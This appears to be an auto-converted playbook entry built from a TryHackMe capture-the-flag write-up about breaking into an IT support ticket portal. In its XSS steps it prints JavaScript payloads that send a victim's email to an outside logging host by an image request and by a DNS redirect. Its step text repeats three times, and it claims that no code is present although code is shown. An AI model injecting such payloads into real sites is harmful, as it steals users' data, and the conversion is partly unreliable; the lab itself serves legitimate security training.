---
id: challenge-that-s-the-ticket-1a228f
name: That's The Ticket
description: Question 1: What is IT Supports email address? As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened: Ports Open | Service 22 | OpenSSH 7.6p1 Ubuntu 80 | nginx 1.14.0 (Ubuntu)
category: web
triggers: [that s the ticket, sql_injection, tryhackme, ticket]
tools: [burpsuite]
artifacts: [.log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-318372e5e62c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# That's The Ticket

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-318372e5e62c.json` (`TECH-EE7E57A0F8501AC5`)
**Source validation:** `imported`

## When to use

- That's The Ticket
- sql_injection
- TryHackMe

## Steps

### 1. Background

IT Support are going to have a bad day, can you get into the admin account? Difficulty: Medium Overall difficulty for me: Easy Documented artifact: IT Support is going to have a really bad day today, but don't think they're stupid! They have really strict firewalls! Using the IT support portal try and make your way into the admin account. Hint: Our HTTP & DNS Logging tool on http://{target_ip} may come in useful!

### 2. HTTP on Port 80

In the home page, we can see that we're able to login or register an account: /login: In the login page, I tried to authentication bypass with SQL injection, but no dice. Then I guess we'll have to register an account in /register: After we registered an account, we can create a ticket. I'll create a ticket for testing purposes: I also tried the IDOR, or Insecure Direct Object Reference, but when I reach /1, it redirects me to the home page. Now, why not test the message box is vulnerable to XSS Documented artifact:

### 3. HTTP on Port 80 (command 2)

In the home page, we can see that we're able to login or register an account: /login: In the login page, I tried to authentication bypass with SQL injection, but no dice. Then I guess we'll have to register an account in /register: After we registered an account, we can create a ticket. I'll create a ticket for testing purposes: I also tried the IDOR, or Insecure Direct Object Reference, but when I reach /1, it redirects me to the home page. Now, why not test the message box is vulnerable to XSS Documented artifact: var i=new Image;i.src="http://cab5af170585946566f5fc8d2578fdd1.log.tryhackme.tech/?"+document.getElementById('email').innerHTML;

### 4. HTTP on Port 80 (command 3)

In the home page, we can see that we're able to login or register an account: /login: In the login page, I tried to authentication bypass with SQL injection, but no dice. Then I guess we'll have to register an account in /register: After we registered an account, we can create a ticket. I'll create a ticket for testing purposes: I also tried the IDOR, or Insecure Direct Object Reference, but when I reach /1, it redirects me to the home page. Now, why not test the message box is vulnerable to XSS Documented artifact: var i = document.getElementById('email').innerText; i = i.replace('@', 'at') i = i.replace('.', 'dot') document.location = 'http://' + i + '.cab5af170585946566f5fc8d2578fdd1.log.tryhackme.tech/';

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
